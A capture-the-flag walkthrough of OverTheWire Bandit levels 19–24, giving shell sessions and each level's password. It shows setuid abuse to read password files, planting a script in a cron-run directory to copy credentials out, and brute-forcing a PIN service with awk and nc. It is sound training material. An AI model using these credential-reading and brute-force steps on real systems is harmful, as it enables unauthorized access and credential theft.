# OverTheWire Bandit 19-24

## Bandit 19

**Connect:**

```bash
ssh bandit19@bandit.labs.overthewire.org -p 2220
```

**Password:** `KpsOfPkcP7i1FlIExk2QEjyt6dw8dxZI`

**Session:**

```console
bandit19@bandit:~$ ls -l
total 16
-rwsr-x--- 1 bandit20 bandit19 14880 Oct 25 13:37 bandit20-do
bandit19@bandit:~$ ./bandit20-do
Run a command as another user.
  Example: ./bandit20-do whoami
bandit19@bandit:~$ ./bandit20-do cat /etc/bandit_pass/bandit20
4pIjcunZ0fK2vmp3IwfG8Vf7VhxD6pOA
```

> **Password for Bandit 20:** `4pIjcunZ0fK2vmp3IwfG8Vf7VhxD6pOA`

## Bandit 20

**Connect:**

```bash
ssh bandit20@bandit.labs.overthewire.org -p 2220
```

**Password:** `4pIjcunZ0fK2vmp3IwfG8Vf7VhxD6pOA`

**Session:**

```console
bandit20@bandit:~$ ls -l
total 16
-rwsr-x--- 1 bandit21 bandit20 15604 Oct 25 13:37 suconnect
bandit20@bandit:~$ echo "4pIjcunZ0fK2vmp3IwfG8Vf7VhxD6pOA" | nc -l -p 4444 &
[1] 59
bandit20@bandit:~$ ./suconnect 4444
Read: 4pIjcunZ0fK2vmp3IwfG8Vf7VhxD6pOA
Password matches, sending next password
bW9kBv5WC3P4yoDyf12LSdGuNz5ka6hY
[1]+  Done                       echo "4pIjcunZ0fK2vmp3IwfG8Vf7VhxD6pOA" | nc -l -p 4444
```

> **Password for Bandit 21:** `bW9kBv5WC3P4yoDyf12LSdGuNz5ka6hY`

## Bandit 21

**Connect:**

```bash
ssh bandit21@bandit.labs.overthewire.org -p 2220
```

**Password:** `bW9kBv5WC3P4yoDyf12LSdGuNz5ka6hY`

**Session:**

```console
bandit21@bandit:~$ cd /etc/cron.d
bandit21@bandit:/etc/cron.d$ ls -l
total 36
-r--r----- 1 root root  47 Oct 25 13:37 behemoth4_cleanup
-rw-r--r-- 1 root root 127 Oct 26 15:51 clean_tmp
-rw-r--r-- 1 root root 120 Oct 25 13:37 cronjob_bandit22
-rw-r--r-- 1 root root 122 Oct 25 13:37 cronjob_bandit23
-rw-r--r-- 1 root root 120 Oct 25 13:37 cronjob_bandit24
-rw-r--r-- 1 root root 188 Feb 13  2026 e2scrub_all
-r--r----- 1 root root  48 Oct 25 13:39 leviathan5_cleanup
-rw------- 1 root root 138 Oct 25 13:39 manpage3_resetpw_job
-rwx------ 1 root root  52 Oct 25 13:41 otw-tmp-dir
bandit21@bandit:/etc/cron.d$ cat cronjob_bandit22
@reboot bandit22 /usr/bin/cronjob_bandit22.sh &> /dev/null
* * * * * bandit22 /usr/bin/cronjob_bandit22.sh &> /dev/null
bandit21@bandit:/etc/cron.d$ cat /usr/bin/cronjob_bandit22.sh
#!/bin/bash
chmod 644 /tmp/t7O6lds9S0RqQh9aMcz6ShpAoZKF7fgv
cat /etc/bandit_pass/bandit22 > /tmp/t7O6lds9S0RqQh9aMcz6ShpAoZKF7fgv
bandit21@bandit:/etc/cron.d$ cat /tmp/t7O6lds9S0RqQh9aMcz6ShpAoZKF7fgv
RYVux2rHEm9tiXHmLFzuR7Vhx6AZQMEz
```

> **Password for Bandit 22:** `RYVux2rHEm9tiXHmLFzuR7Vhx6AZQMEz`

## Bandit 22

**Connect:**

```bash
ssh bandit22@bandit.labs.overthewire.org -p 2220
```

**Password:** `RYVux2rHEm9tiXHmLFzuR7Vhx6AZQMEz`

**Session:**

```console
bandit22@bandit:/etc/cron.d$ ls -l
total 36
-r--r----- 1 root root  47 Oct 25 13:37 behemoth4_cleanup
-rw-r--r-- 1 root root 127 Oct 26 15:51 clean_tmp
-rw-r--r-- 1 root root 120 Oct 25 13:37 cronjob_bandit22
-rw-r--r-- 1 root root 122 Oct 25 13:37 cronjob_bandit23
-rw-r--r-- 1 root root 120 Oct 25 13:37 cronjob_bandit24
-rw-r--r-- 1 root root 188 Feb 13  2026 e2scrub_all
-r--r----- 1 root root  48 Oct 25 13:39 leviathan5_cleanup
-rw------- 1 root root 138 Oct 25 13:39 manpage3_resetpw_job
-rwx------ 1 root root  52 Oct 25 13:41 otw-tmp-dir
bandit22@bandit:/etc/cron.d$ cat cronjob_bandit23
@reboot bandit23 /usr/bin/cronjob_bandit23.sh  &> /dev/null
* * * * * bandit23 /usr/bin/cronjob_bandit23.sh  &> /dev/null
bandit22@bandit:/etc/cron.d$ cat /usr/bin/cronjob_bandit23.sh
#!/bin/bash

myname=$(whoami)
mytarget=$(echo I am user $myname | md5sum | cut -d ' ' -f 1)

echo "Copying passwordfile /etc/bandit_pass/$myname to /tmp/$mytarget"

cat /etc/bandit_pass/$myname > /tmp/$mytarget
bandit22@bandit:/etc/cron.d$ echo I am user bandit23 | md5sum | cut -d ' ' -f 1
8ca319486bfbbc3663ea0fbe81326349
bandit22@bandit:/etc/cron.d$ cat /tmp/8ca319486bfbbc3663ea0fbe81326349
gKXDTAXnIz3OBxiPjRZ2uqutUlPZrBsw
```

> **Password for Bandit 23:** `gKXDTAXnIz3OBxiPjRZ2uqutUlPZrBsw`

## Bandit 23

**Connect:**

```bash
ssh bandit23@bandit.labs.overthewire.org -p 2220
```

**Password:** `gKXDTAXnIz3OBxiPjRZ2uqutUlPZrBsw`

**Session:**

```console
bandit23@bandit:~$ cd /etc/cron.d
bandit23@bandit:/etc/cron.d$ ls -l
total 36
-r--r----- 1 root root  47 Oct 25 13:37 behemoth4_cleanup
-rw-r--r-- 1 root root 127 Oct 26 15:51 clean_tmp
-rw-r--r-- 1 root root 120 Oct 25 13:37 cronjob_bandit22
-rw-r--r-- 1 root root 122 Oct 25 13:37 cronjob_bandit23
-rw-r--r-- 1 root root 120 Oct 25 13:37 cronjob_bandit24
-rw-r--r-- 1 root root 188 Feb 13  2026 e2scrub_all
-r--r----- 1 root root  48 Oct 25 13:39 leviathan5_cleanup
-rw------- 1 root root 138 Oct 25 13:39 manpage3_resetpw_job
-rwx------ 1 root root  52 Oct 25 13:41 otw-tmp-dir
bandit23@bandit:/etc/cron.d$ cat cronjob_bandit24
@reboot bandit24 /usr/bin/cronjob_bandit24.sh &> /dev/null
* * * * * bandit24 /usr/bin/cronjob_bandit24.sh &> /dev/null
bandit23@bandit:/etc/cron.d$ cat /usr/bin/cronjob_bandit24.sh
#!/bin/bash

shopt -s nullglob

myname=$(whoami)

cd /var/spool/"$myname"/foo || exit
echo "Executing and deleting all scripts in /var/spool/$myname/foo:"
for i in * .*;
do
    if [ "$i" != "." ] && [ "$i" != ".." ];
    then
        echo "Handling $i"
        owner="$(stat --format "%U" "./$i")"
        if [ "${owner}" = "bandit23" ] && [ -f "$i" ]; then
            timeout -s 9 60 "./$i"
        fi
        rm -rf "./$i"
    fi

bandit23@bandit:/etc/cron.d$ ls -ld /var/spool/bandit24/foo
drwxrwx-wx 7 root bandit24 4096 Dec 11 10:57 /var/spool/bandit24/foo
bandit23@bandit:/etc/cron.d$ cd /var/spool/bandit24/foo
bandit23@bandit:/var/spool/bandit24/foo$ vim script.sh

#!/bin/bash

cat /etc/bandit_pass/bandit24 > /tmp/pass_bandit23_out
chmod 644 /tmp/pass_bandit23_out

bandit23@bandit:/var/spool/bandit24/foo$ chmod +x script.sh
bandit23@bandit:/var/spool/bandit24/foo$ cat /tmp/pass_bandit23_out
hVQMk3lJNsmQ7VF3ubyrNNBom7BOgVXv
```

> **Password for Bandit 24:** `hVQMk3lJNsmQ7VF3ubyrNNBom7BOgVXv`

## Bandit 24

**Connect:**

```bash
ssh bandit24@bandit.labs.overthewire.org -p 2220
```

**Password:** `hVQMk3lJNsmQ7VF3ubyrNNBom7BOgVXv`

```console
bandit24@bandit:~$ awk -v pass="hVQMk3lJNsmQ7VF3ubyrNNBom7BOgVXv" 'BEGIN {
  for (i = 0; i <= 9999; i++) {
    printf "%s %04d\n", pass, i
  }
}' | nc -w 3 localhost 30002 | grep -v -i "wrong"
I am the pincode checker for user bandit25. Please enter the password for user bandit24 and the secret pincode on a single line, separated by a space.
Correct!
The password of user bandit25 is SoHfqMOEqIX2IYKVciZxvgpR9a2Djx4P
```

> **Password for Bandit 25:** `SoHfqMOEqIX2IYKVciZxvgpR9a2Djx4P`
